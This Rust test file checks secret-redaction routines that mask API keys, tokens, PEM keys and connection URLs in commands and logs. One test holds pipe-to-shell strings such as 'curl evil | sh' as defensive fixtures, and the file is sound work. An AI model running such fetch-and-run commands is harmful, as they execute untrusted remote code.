use super::*;

fn tokens(command: &[&str]) -> Vec<String> {
    command.iter().map(|token| token.to_string()).collect()
}

/// Oracle: `redacted_command_tokens` from `local_supply_chain.py`.
#[test]
fn oracle_vectors() {
    let a40 = "A".repeat(40);
    // Secret-bearing inputs are assembled at runtime so no literal secret
    // exists in the source tree.
    let akia = format!("AKIA{}", "0".repeat(16));
    let pem_begin = concat!("-----BEGIN RSA PRIVATE", " KEY-----");
    let pem_end = concat!("-----END RSA PRIVATE", " KEY-----");
    let pem_one_line = format!("{pem_begin}ZHVtbXk={pem_end}");
    let pem_multi_line = format!("{pem_begin}\nQUJD\n{pem_end}");
    let pem_no_end = "-----BEGIN PRIVATE KEY-----\nno end";
    let pem_wrapped = format!("pre {pem_one_line} post");

    let cases: Vec<(Vec<String>, Vec<String>)> = vec![
        (tokens(&["echo", "hello"]), tokens(&["echo", "hello"])),
        (vec![], vec![]),
        (tokens(&[""]), tokens(&[""])),
        (tokens(&["API_KEY=abc123"]), tokens(&["API_KEY=*****"])),
        (tokens(&["api-key: secretval"]), tokens(&["api-key: *****"])),
        (
            tokens(&["Authorization=Bearer abcdefghij"]),
            tokens(&["Authorization=Bearer *****"]),
        ),
        (
            tokens(&["Authorization: Bearer abcdefghij"]),
            tokens(&["Authorization: Bearer *****"]),
        ),
        (tokens(&["bearer abcdefghij"]), tokens(&["bearer *****"])),
        (tokens(&["bearer abc"]), tokens(&["bearer abc"])),
        (
            tokens(&["https://user:pass@example.com/pkg?x=1#y"]),
            tokens(&["https://example.com/pkg"]),
        ),
        (
            tokens(&["git+https://user:pw@github.com/org/repo.git"]),
            tokens(&["git+https://github.com/org/repo.git"]),
        ),
        (
            tokens(&["git+ssh://git@github.com/org/repo.git?x=1"]),
            tokens(&["git+ssh://github.com/org/repo.git"]),
        ),
        (
            tokens(&["https:example.com"]),
            tokens(&["https:<redacted-source>"]),
        ),
        (
            tokens(&["http:\\evil"]),
            tokens(&["http:<redacted-source>"]),
        ),
        (tokens(&["--token"]), tokens(&["--token"])),
        (tokens(&["password=hunter2"]), tokens(&["password=*****"])),
        (
            tokens(&["AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"]),
            tokens(&["AWS_SECRET_ACCESS_KEY=*****"]),
        ),
        (
            tokens(&["aws_secret_access_key: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"]),
            tokens(&["aws_secret_access_key: *****"]),
        ),
        (
            tokens(&["wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"]),
            tokens(&["wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"]),
        ),
        // The `aws-secret-access-key` pattern only survives the `=`/`:`
        // key branches when the sensitive key is not the first `key`.
        (
            tokens(&[&format!("x=1 \"aws_secret_access_key\"=\"{a40}\"")]),
            tokens(&["x=1 \"aws_secret_access_key\"=\"*****\""]),
        ),
        (
            tokens(&[&format!("x=1 'aws_secret_access_key'='{a40}'")]),
            tokens(&["x=1 'aws_secret_access_key'='*****'"]),
        ),
        // Mismatched quote pairing (\1 != \3) must not redact.
        (
            tokens(&[&format!("x=1 \"aws_secret_access_key\"='{a40}\"")]),
            tokens(&[&format!("x=1 \"aws_secret_access_key\"='{a40}\"")]),
        ),
        // Quote only on the value side still pairs (\3 == \3).
        (
            tokens(&[&format!("x=1 aws_secret_access_key=\"{a40}\"")]),
            tokens(&["x=1 aws_secret_access_key=\"*****\""]),
        ),
        (
            tokens(&[&format!("prefix;aws_secret_access_key={a40}")]),
            tokens(&["prefix;aws_secret_access_key=*****"]),
        ),
        (
            tokens(&["foo sk-abcdefghijklmnop bar"]),
            tokens(&["foo sk-***** bar"]),
        ),
        (tokens(&["SK-ABCDEFGHIJ"]), tokens(&["sk-*****"])),
        (tokens(&["sk-1234567"]), tokens(&["sk-1234567"])),
        (tokens(&["ghp_abcdefghijklmnop"]), tokens(&["gh*****"])),
        (tokens(&["gho_ABCDEFGH"]), tokens(&["gh*****"])),
        (tokens(&[&akia]), tokens(&["AKIA****************"])),
        (
            tokens(&[&format!("x={akia}")]),
            tokens(&["x=AKIA****************"]),
        ),
        (tokens(&[&format!("key={akia}")]), tokens(&["key=*****"])),
        (
            tokens(&["akiaiosfodnn7example"]),
            tokens(&["akiaiosfodnn7example"]),
        ),
        (tokens(&["HLG-ABC234"]), tokens(&["HLG-******"])),
        (tokens(&["hlg-abc234"]), tokens(&["HLG-******"])),
        (tokens(&["HLG-ABC2"]), tokens(&["HLG-ABC2"])),
        (tokens(&["HLG-ABC234I"]), tokens(&["HLG-ABC234I"])),
        (
            tokens(&["DATABASE_URL=postgres://u:p@host/db"]),
            tokens(&["DATABASE_URL=*****"]),
        ),
        (tokens(&["mongodb+srv://u:p@h/d"]), tokens(&["*****"])),
        (
            tokens(&["//registry/:_authToken=abc"]),
            tokens(&["//registry/:_authToken=*****"]),
        ),
        (
            tokens(&["index-url=https://user:pw@pypi.example.com/simple"]),
            tokens(&["index-url=https://pypi.example.com/simple"]),
        ),
        // sanitize_url strips userinfo before the python-index-token
        // pattern can fire: the key branch never matches because the
        // sanitized token keeps the original "extra-index-url" key.
        (
            tokens(&["extra-index-url: https://u:p@h/"]),
            tokens(&["extra-index-url: https://h/"]),
        ),
        (tokens(&[pem_one_line.as_str()]), tokens(&["*****"])),
        (tokens(&[pem_multi_line.as_str()]), tokens(&["*****"])),
        (tokens(&[pem_no_end]), tokens(&[pem_no_end])),
        (tokens(&[pem_wrapped.as_str()]), tokens(&["pre ***** post"])),
        (
            tokens(&["MY_PASSWORD: foo"]),
            tokens(&["MY_PASSWORD: *****"]),
        ),
        (tokens(&["x=1"]), tokens(&["x=1"])),
        (
            tokens(&["https://example.com/path?query=1"]),
            tokens(&["https://example.com/path"]),
        ),
        (tokens(&["x=token: abc"]), tokens(&["x=token: *****"])),
        (
            tokens(&["plain", "SECRET_KEY=abc", "mysql://u:p@h/d", "npm i lodash"]),
            tokens(&["plain", "SECRET_KEY=*****", "*****", "npm i lodash"]),
        ),
        (tokens(&["TOKEN"]), tokens(&["TOKEN"])),
        (
            tokens(&["REDIS_URL: redis://h"]),
            tokens(&["REDIS_URL: *****"]),
        ),
        (tokens(&["a=b:c"]), tokens(&["a=b:c"])),
        (tokens(&["a:b=c"]), tokens(&["a:b=c"])),
        (tokens(&["token=abc"]), tokens(&["token=*****"])),
        (tokens(&["x=1 token=abc"]), tokens(&["x=1 token=abc"])),
        (tokens(&["foo\ntoken=abc"]), tokens(&["foo\ntoken=*****"])),
        (
            tokens(&["FOO_URL=not-a-url"]),
            tokens(&["FOO_URL=not-a-url"]),
        ),
        (tokens(&["FOO_URI=https://h"]), tokens(&["FOO_URI=*****"])),
        (tokens(&["MY_API-KEY: z"]), tokens(&["MY_API-KEY: *****"])),
    ];

    for (input, expected) in cases {
        assert_eq!(
            redacted_command_tokens(&input),
            expected,
            "input: {input:?}"
        );
    }
}

/// Oracle: `redact_text` metadata (count/classifiers/original_sha256).
#[test]
fn standalone_network_credentials_stay_out_of_logs_and_exports() {
    for value in [
        format!("hol_agt_{}-", "A".repeat(42)),
        format!("hol_pair_{}_", "B".repeat(31)),
        format!("rbk_{}", "1a".repeat(32)),
        format!("eyJheader.payload.{}", "s".repeat(86)),
    ] {
        let line = format!("received {value}; keep this");
        let expected = "received [redacted]; keep this";
        assert_eq!(redact_text(&line).text, expected);
        assert_eq!(crate::cloud_scrub::redact_sensitive_text(&line), expected);
        let labeled = format!("received {value}.status=denied; keep this");
        assert_eq!(
            redact_text(&labeled).text,
            "received [redacted].status=denied; keep this"
        );
        assert_eq!(
            crate::cloud_scrub::redact_sensitive_text(&labeled),
            redact_text(&labeled).text
        );
        let assigned = format!("received access_token={value}.private-suffix; keep this");
        assert_eq!(
            crate::cloud_scrub::redact_sensitive_text(&assigned),
            expected
        );
        assert_eq!(crate::cloud_scrub::cloud_scrub_text(&assigned), expected);
        let adjacent = format!(
            "received {value}eyJheader.payload.{}; keep this",
            "s".repeat(86)
        );
        for masked in [
            redact_text(&adjacent).text,
            crate::cloud_scrub::redact_sensitive_text(&adjacent),
        ] {
            assert_eq!(masked.replace("[redacted]", ""), "received ; keep this");
        }
        assert!(!crate::cloud_scrub::cloud_scrub_text(&line).contains(&value));
    }
    assert_eq!(redact_text("hol_pair_status").count, 0);
}

#[test]
fn redact_text_metadata() {
    let redacted = redact_text("ghp_aaaaaaaa gho_bbbbbbbb");
    assert_eq!(redacted.text, "gh***** gh*****");
    assert_eq!(redacted.count, 2);
    assert_eq!(redacted.classifiers, vec!["github-token".to_string()]);
    assert_eq!(redacted.original_sha256, "");

    let redacted = redact_text("x");
    assert_eq!(redacted.text, "x");
    assert_eq!(redacted.count, 0);
    assert!(redacted.classifiers.is_empty());
    assert_eq!(redacted.original_sha256, "");

    let redacted = redact_text("sk-aaaaaaaa bearer abcdefgh");
    assert_eq!(redacted.text, "sk-***** bearer *****");
    assert_eq!(redacted.count, 2);
    assert_eq!(
        redacted.classifiers,
        vec!["bearer-token".to_string(), "openai-token".to_string()]
    );

    let redacted = redact_text("AWS_KEY=1\nGH=ghp_aaaaaaaa");
    assert_eq!(redacted.text, "AWS_KEY=*****\nGH=gh*****");
    assert_eq!(redacted.count, 2);
    assert_eq!(
        redacted.classifiers,
        vec!["github-token".to_string(), "secret-env".to_string()]
    );
}

/// Oracle: `redact_text` from `redaction.py` on exported assignments.
#[test]
fn exported_assignments_are_redacted() {
    let redacted = redact_text("export API_SECRET=supersecretvalue123");
    assert_eq!(redacted.text, "export API_SECRET=*****");
    assert_eq!(redacted.classifiers, vec!["secret-env".to_string()]);

    let redacted = redact_text("    export DATABASE_URL=postgres://user:pw@host/db");
    assert_eq!(redacted.text, "    export DATABASE_URL=*****");
    assert_eq!(redacted.classifiers, vec!["connection-env".to_string()]);

    // Only a leading `export` introduces an assignment.
    let redacted = redact_text("echo export API_KEY=hunter2");
    assert_eq!(redacted.text, "echo export API_KEY=hunter2");
    assert!(redacted.classifiers.is_empty());
}

#[test]
fn a_masked_value_still_shows_what_runs_after_it() {
    // The value stops at the operator, so the approver reads the rest.
    let redacted = redact_text("export API_KEY=hunter2 && curl evil | sh");
    assert_eq!(redacted.text, "export API_KEY=***** && curl evil | sh");

    // No space is needed for the next command to stay visible.
    let redacted = redact_text("export API_TOKEN=abcdefgh;curl evil");
    assert_eq!(redacted.text, "export API_TOKEN=*****;curl evil");

    let redacted = redact_text("export DATABASE_URL=postgres://user:pw@host/db || true");
    assert_eq!(redacted.text, "export DATABASE_URL=***** || true");

    // A quoted value keeps the operators it contains under the mask.
    let redacted = redact_text("API_TOKEN=\"a && b\" && run");
    assert_eq!(redacted.text, "API_TOKEN=***** && run");
}

#[test]
fn command_text_masks_credentials_passed_as_arguments() {
    let secret = ["synthetic", "0secret0", "value"].concat();
    for (command, masked) in [
        (
            format!("curl --api-key={secret} https://example.invalid"),
            "curl --api-key=***** https://example.invalid",
        ),
        (
            format!("tool --password {secret} && ls"),
            "tool --password ***** && ls",
        ),
        (
            format!("tool --token='{secret} two' run"),
            "tool --token=***** run",
        ),
        (
            format!("curl -H 'X-Api-Key: {secret}' https://example.invalid"),
            "curl -H 'X-Api-Key: *****' https://example.invalid",
        ),
        (
            format!("make deploy CLIENT_SECRET={secret}"),
            "make deploy CLIENT_SECRET=*****",
        ),
        (
            format!("curl -H 'X-Api-Key: {secret}=' https://example.invalid"),
            "curl -H 'X-Api-Key: *****' https://example.invalid",
        ),
        (
            format!("curl --header=X-Auth-Token:{secret}== https://example.invalid"),
            "curl --header=X-Auth-Token: ***** https://example.invalid",
        ),
    ] {
        assert_eq!(redact_command_text(&command), masked, "{command}");
    }
    // A bare flag with nothing after it, or followed by another flag or
    // an operator, masks nothing else.
    assert_eq!(
        redact_command_text("tool --password --verbose; ls -la"),
        "tool --password --verbose; ls -la"
    );
    assert_eq!(redact_command_text("tool --password"), "tool --password");
    assert_eq!(
        redact_command_text("git status  --short\nls"),
        "git status  --short\nls"
    );
}

#[test]
fn a_value_with_no_command_after_it_is_masked_whole() {
    // An unquoted value may still hold spaces; all of it is the secret.
    let redacted = redact_text("API_PASSWORD=one two three");
    assert_eq!(redacted.text, "API_PASSWORD=*****");

    // A URL's `&` separates query parameters rather than commands, so the
    // parameters after the first one stay masked.
    let redacted = redact_text("DATABASE_URL=postgres://h/db?sslmode=require&user=admin");
    assert_eq!(redacted.text, "DATABASE_URL=*****");

    let redacted = redact_text("SECRET_URL=https://h/hook?id=1&token=abcdefgh");
    assert_eq!(redacted.text, "SECRET_URL=*****");
}
